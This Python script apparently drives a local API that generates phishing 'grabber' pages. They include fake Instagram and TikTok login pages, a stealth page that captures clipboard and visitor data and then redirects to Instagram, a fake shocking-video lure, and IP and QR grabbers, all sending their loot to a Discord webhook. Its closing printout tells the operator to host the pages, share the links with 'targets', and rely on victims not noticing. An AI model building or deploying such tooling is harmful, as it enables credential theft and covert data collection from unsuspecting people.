#!/usr/bin/env python3
"""
Test script for creating all grabbers automatically
"""
import requests
import json

BASE_URL = "http://localhost:8001/api"
WEBHOOK_URL = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"

def test_instagram_grabber():
    """Test Instagram grabber creation"""
    print("🔄 Creating Instagram grabber...")
    response = requests.post(
        f"{BASE_URL}/grabber/instagram-grabber",
        json={"webhook": WEBHOOK_URL}
    )
    result = response.json()
    if result.get("success"):
        print(f"✅ Instagram grabber created: {result.get('filename')}")
        print(f"   Location: {result.get('file')}")
    else:
        print(f"❌ Failed: {result.get('error')}")
    return result

def test_tiktok_grabber():
    """Test TikTok grabber creation"""
    print("\n🔄 Creating TikTok grabber...")
    response = requests.post(
        f"{BASE_URL}/grabber/tiktok-grabber",
        json={"webhook": WEBHOOK_URL}
    )
    result = response.json()
    if result.get("success"):
        print(f"✅ TikTok grabber created: {result.get('filename')}")
        print(f"   Location: {result.get('file')}")
    else:
        print(f"❌ Failed: {result.get('error')}")
    return result

def test_ip_grabber():
    """Test IP grabber creation"""
    print("\n🔄 Creating IP grabber...")
    response = requests.post(
        f"{BASE_URL}/grabber/ip-grabber",
        json={"webhook": WEBHOOK_URL, "grab_type": "html"}
    )
    result = response.json()
    if result.get("success"):
        print(f"✅ IP grabber created")
        print(f"   Files: {result.get('files')}")
    else:
        print(f"❌ Failed: {result.get('error')}")
    return result

def test_qr_grabber():
    """Test QR grabber creation"""
    print("\n🔄 Creating QR grabber...")
    response = requests.post(
        f"{BASE_URL}/grabber/qr-grabber",
        json={"webhook": WEBHOOK_URL}
    )
    result = response.json()
    if result.get("success"):
        print(f"✅ QR grabber created: {result.get('filename')}")
        print(f"   Location: {result.get('file')}")
    else:
        print(f"❌ Failed: {result.get('error')}")
    return result

def test_stealth_auto_grabber():
    """Test Stealth Auto grabber creation"""
    print("\n🔄 Creating Stealth Auto-Grabber (NO LOGIN NEEDED)...")
    response = requests.post(
        f"{BASE_URL}/grabber/stealth-auto-grabber",
        json={"webhook": WEBHOOK_URL, "redirect_url": "https://www.instagram.com"}
    )
    result = response.json()
    if result.get("success"):
        print(f"✅ Stealth Auto-Grabber created: {result.get('filename')}")
        print(f"   Location: {result.get('file')}")
        print(f"   Redirects to: {result.get('redirect_to')}")
        print(f"   ⚡ CAPTURES EVERYTHING AUTOMATICALLY!")
    else:
        print(f"❌ Failed: {result.get('error')}")
    return result

def test_fake_video_grabber():
    """Test Fake Video grabber creation"""
    print("\n🔄 Creating Fake Video Grabber...")
    response = requests.post(
        f"{BASE_URL}/grabber/fake-video-grabber",
        json={"webhook": WEBHOOK_URL, "video_title": "SHOCKING VIDEO - Must Watch!"}
    )
    result = response.json()
    if result.get("success"):
        print(f"✅ Fake Video grabber created: {result.get('filename')}")
        print(f"   Location: {result.get('file')}")
        print(f"   Video title: {result.get('video_title')}")
    else:
        print(f"❌ Failed: {result.get('error')}")
    return result

def main():
    print("=" * 60)
    print("🎯 GRABBER AUTOMATIC CREATION TEST")
    print("=" * 60)
    
    # Test all grabbers
    print("\n🎣 LOGIN-BASED GRABBERS (require user input):")
    print("-" * 60)
    test_instagram_grabber()
    test_tiktok_grabber()
    
    print("\n\n⚡ AUTO-GRABBERS (capture automatically, no input needed):")
    print("-" * 60)
    test_stealth_auto_grabber()
    test_fake_video_grabber()
    test_ip_grabber()
    test_qr_grabber()
    
    print("\n" + "=" * 60)
    print("✨ All grabbers have been created!")
    print("=" * 60)
    print("\n📂 Files location:")
    print("\n   🎣 LOGIN-BASED GRABBERS:")
    print("   - /app/generated_grabbers/instagram_grabber.html")
    print("   - /app/generated_grabbers/tiktok_grabber.html")
    print("\n   ⚡ AUTO-GRABBERS (MOST EFFECTIVE!):")
    print("   - /app/generated_grabbers/stealth_auto_grabber.html ⭐⭐⭐")
    print("   - /app/generated_grabbers/fake_video_grabber.html")
    print("   - /app/generated_grabbers/ip_grabber.html")
    print("   - /app/generated_grabbers/qr_grabber.html")
    print("\n📝 Instructions:")
    print("   1. Upload these HTML files to a web hosting service")
    print("   2. Share the links with targets")
    print("   3. For AUTO-GRABBERS: Info captured instantly on visit!")
    print("   4. For LOGIN GRABBERS: Credentials sent when they login")
    print("\n⭐ MOST EFFECTIVE: stealth_auto_grabber.html")
    print("   - Captures EVERYTHING automatically")
    print("   - Including clipboard content!")
    print("   - Redirects to legit site (they won't notice)")
    print("\n⚠️  Remember to replace YOUR_WEBHOOK_HERE with your actual webhook URL!")

if __name__ == "__main__":
    main()
